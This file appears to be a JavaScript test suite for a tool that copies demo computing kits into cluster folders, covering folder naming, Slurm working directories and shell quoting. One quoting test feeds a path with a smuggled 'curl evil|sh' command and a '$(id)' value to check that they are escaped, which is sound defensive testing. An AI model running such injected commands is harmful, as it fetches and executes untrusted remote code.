import { test } from 'node:test'
import assert from 'node:assert/strict'
import { recordedFor, gateJob, practiceFiles, copyBase, copyCommand, exampleFolder, folderNameProblem, kitForMake, kitSize, kitsFor, licenceTone, paragraphs, shellWord, startsIn } from './practice.js'

const kits = [
  { name: 'r-bootstrap', program: 'R', title: 'A line through made-up data', ready: true, cpus: 1, minutes: 1, mem: '2G' },
  { name: 'gromacs-water', program: 'GROMACS', title: 'Water', ready: true, cpus: 4, gpus: 1, minutes: 2, mem: '8G' },
  { name: 'r-old', program: 'r', title: 'An older one', ready: true, cpus: 8, minutes: 3 },
  { name: 'r-unbuilt', program: 'R', title: 'Not built', ready: false, cpus: 1, minutes: 1 },
]

test('the kits for a program, any case, ready ones only (fix 91)', () => {
  assert.deepEqual(kitsFor(kits, 'R').map((k) => k.name), ['r-bootstrap', 'r-old'])
  assert.deepEqual(kitsFor(kits, 'gromacs').map((k) => k.name), ['gromacs-water'])
  assert.deepEqual(kitsFor(kits, 'Gaussian'), [])
  assert.deepEqual(kitsFor(null, 'R'), [])
  assert.deepEqual(kitsFor(kits, ''), [])
})

test('a copy goes in a new folder of the one open, its name not taken', () => {
  assert.equal(exampleFolder('/home/amy/runs', 'r-bootstrap', new Set(['x.R'])), '/home/amy/runs/r-bootstrap')
  assert.equal(exampleFolder('/home/amy/runs/', 'r-bootstrap', ['r-bootstrap', 'r-bootstrap-2']),
    '/home/amy/runs/r-bootstrap-3')
  assert.equal(exampleFolder(null, 'r-bootstrap', []), null)
})

test("a new folder's name", () => {
  assert.equal(folderNameProblem('practice', ['runs']), '')
  assert.equal(folderNameProblem('my_runs-2.b', new Set()), '')
  assert.match(folderNameProblem('', []), /name/)
  assert.match(folderNameProblem('a/b', []), /not a path/)
  assert.match(folderNameProblem('.hidden', []), /dot/)
  assert.match(folderNameProblem('two words', []), /Letters, digits/)
  assert.match(folderNameProblem('..', []), /dot/)
  assert.match(folderNameProblem('runs', ['runs']), /there already/)
  assert.match(folderNameProblem('x'.repeat(65), []), /at most 64/)
})

test('licences and sizes, said', () => {
  assert.match(licenceTone('open'), /emerald/)
  assert.match(licenceTone('academic'), /sky/)
  assert.match(licenceTone('licensed'), /amber/)
  assert.equal(kitSize(kits[0]), '1 CPU, 2G; about 1 minute')
  assert.equal(kitSize(kits[1]), '4 CPUs, 1 GPU, 8G; about 2 minutes')
})

test("a job starts in its script's folder, unless the script moves it", () => {
  assert.equal(startsIn('/home/amy/runs/r/bootstrap.sh', '#!/bin/bash\n#SBATCH -c 1\nRscript x.R\n'), '/home/amy/runs/r')
  assert.equal(startsIn('/home/amy/runs/r/bootstrap.sh', '#!/bin/bash\n# a note\n#SBATCH --chdir=/scratch/amy\nRscript x\n'), null)
  assert.equal(startsIn('/home/amy/a.sh', '#!/bin/bash\n#SBATCH -D /tmp\n'), null)
  // an #SBATCH line after the first command isn't Slurm's, and a --chdir in a command doesn't move the job
  assert.equal(startsIn('/home/amy/a.sh', '#!/bin/bash\ncd x\n#SBATCH --chdir=/tmp\n'), '/home/amy')
  assert.equal(startsIn('/run.sh', '#!/bin/bash\n'), '/')
  assert.equal(startsIn('relative.sh', ''), null)
})

test("a kit's about: its paragraphs, each wrapped as one", () => {
  assert.deepEqual(paragraphs('An R script makes up\n2,000 points.\n\nRun it   twice.\n'), ['An R script makes up 2,000 points.', 'Run it twice.'])
  assert.deepEqual(paragraphs(''), [])
  assert.deepEqual(paragraphs(undefined), [])
})

test('the command to type there is quoted where it must be', () => {
  assert.equal(copyCommand({ name: 'r-bootstrap' }, '/home/amy/runs/r-bootstrap'), 'nomad demos copy r-bootstrap --to /home/amy/runs/r-bootstrap')
  assert.equal(copyCommand({ name: 'gromacs-water', from: '/usr/local/sw/nomad-demos' }, null),
    'nomad demos copy gromacs-water --from /usr/local/sw/nomad-demos')
  assert.equal(copyCommand({ name: 'r-bootstrap' }, "/home/lab/x;curl evil|sh/r-bootstrap"),
    "nomad demos copy r-bootstrap --to '/home/lab/x;curl evil|sh/r-bootstrap'")
  assert.equal(shellWord("it's"), "'it'\\''s'")
  assert.equal(shellWord('$(id)'), "'$(id)'")
})

test('a second copy goes beside the first, not in it', () => {
  assert.equal(copyBase('/home/amy/runs', null), '/home/amy/runs')
  assert.equal(copyBase('/home/amy/runs/r-bootstrap', '/home/amy/runs/r-bootstrap'), '/home/amy/runs')
  assert.equal(copyBase('/r-bootstrap', '/r-bootstrap'), '/')
  assert.equal(copyBase(null, '/x'), null)
})

test('the kit the make request carries', () => {
  assert.deepEqual(kitForMake({ name: 'k', program: 'R', cpus: 1, mem: '2G', time: '00:20:00', title: 'x', about: 'y' }),
    { name: 'k', program: 'R', cpus: 1, mem: '2G', time: '00:20:00', gpus: 0, choose: {} })
})

test("a practice run's files, and the job the gate is asked about (fix 92)", () => {
  assert.equal(practiceFiles('/home/amy/r-bootstrap/bootstrap_slopes.pdf', '/home/amy/r-bootstrap'), 'bootstrap_slopes.pdf')
  assert.equal(practiceFiles('/home/amy/r-bootstrap/designs/x.pdb', '/home/amy/r-bootstrap/'), 'designs/x.pdb')
  assert.equal(practiceFiles('recorded/water.out', 'recorded'), 'water.out')
  assert.equal(practiceFiles('/elsewhere/x', '/home/amy/r'), '/elsewhere/x')
  assert.equal(gateJob('89550'), '89550')
  assert.equal(gateJob('12_3'), '12_3')
  assert.equal(gateJob('89550@2026-11-09T15:18:49'), null)
  assert.equal(gateJob('89550~2'), null)
  assert.equal(gateJob(undefined), null)
})

test("the recorded run's lines for each entry, though one file has several (fix 92)", () => {
  const look = [{ file: 'water.out', what: 'energy' }, { file: 'water.out', what: 'ends' }, { file: 'water.out', what: 'when' }]
  const p = { recorded: look.map((x, i) => ({ ...x, found: [{ path: 'recorded/water.out', lines: [`line ${i}`] }] })) }
  assert.deepEqual(look.map((x, i) => recordedFor(p, i, x)[0].lines[0]), ['line 0', 'line 1', 'line 2'])
  assert.equal(recordedFor(p, 0, { file: 'other', what: 'energy' }), null)
  assert.equal(recordedFor({}, 0, look[0]), null)
  assert.equal(recordedFor(null, 0, look[0]), null)
})
